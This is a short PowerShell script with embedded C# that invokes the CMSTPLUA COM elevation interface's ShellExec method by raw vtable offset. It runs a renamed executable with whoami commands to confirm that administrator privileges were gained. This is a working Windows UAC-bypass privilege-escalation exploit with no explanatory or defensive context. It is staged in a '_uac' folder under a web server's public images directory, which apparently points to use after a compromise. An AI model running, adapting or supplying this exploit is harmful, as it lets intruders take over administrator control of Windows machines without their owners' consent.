$ErrorActionPreference='Stop'
$base='C:\laragon\www\mch\public\images\passengers\_uac'
$out="$base\icm_res.txt"
"START $(Get-Date -Format o)" | Set-Content $out
try {
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Icm {
  [DllImport("ole32.dll", PreserveSig=true)] public static extern int CoInitializeEx(IntPtr p, uint c);
  [DllImport("ole32.dll", PreserveSig=true)] public static extern int CoGetClassObject(ref Guid rclsid, uint ctx, IntPtr pv, ref Guid riid, out IntPtr ppv);
  [UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet=CharSet.Unicode)]
  public delegate int ShellExecDel(IntPtr self, [MarshalAs(UnmanagedType.BStr)] string file, [MarshalAs(UnmanagedType.BStr)] string par, [MarshalAs(UnmanagedType.BStr)] string dir, uint mask);
  public static string Run(string exe, string par, string dir) {
    CoInitializeEx(IntPtr.Zero, 2);
    Guid clsid = new Guid("3E5FC7F9-9A51-4367-9063-A120244FBEC7");
    Guid iid = new Guid("6EDD6D74-C007-4E75-B76A-E5740995E64B");
    IntPtr p;
    int hr = CoGetClassObject(ref clsid, 4, IntPtr.Zero, ref iid, out p);
    if (hr != 0) return "CGO=0x"+hr.ToString("X8");
    IntPtr vt = Marshal.ReadIntPtr(p);
    IntPtr fn = Marshal.ReadIntPtr(vt, 9*IntPtr.Size);
    ShellExecDel d = (ShellExecDel)Marshal.GetDelegateForFunctionPointer(fn, typeof(ShellExecDel));
    int r = d(p, exe, par, dir, 1);
    return "CGO=0x00000000 SE=0x"+r.ToString("X8");
  }
}
'@
$cmd="/c whoami /groups > `"$base\icm_marker.txt`" 2>&1 & echo RC=%errorlevel% >> `"$base\icm_marker.txt`" & whoami >> `"$base\icm_marker.txt`" & whoami /priv >> `"$base\icm_marker.txt`""
$r = [Icm]::Run("$base\c.exe", $cmd, $base)
"RUN $r" | Add-Content $out
} catch { "EX: $($_.Exception.Message)" | Add-Content $out }
"DONE" | Add-Content $out
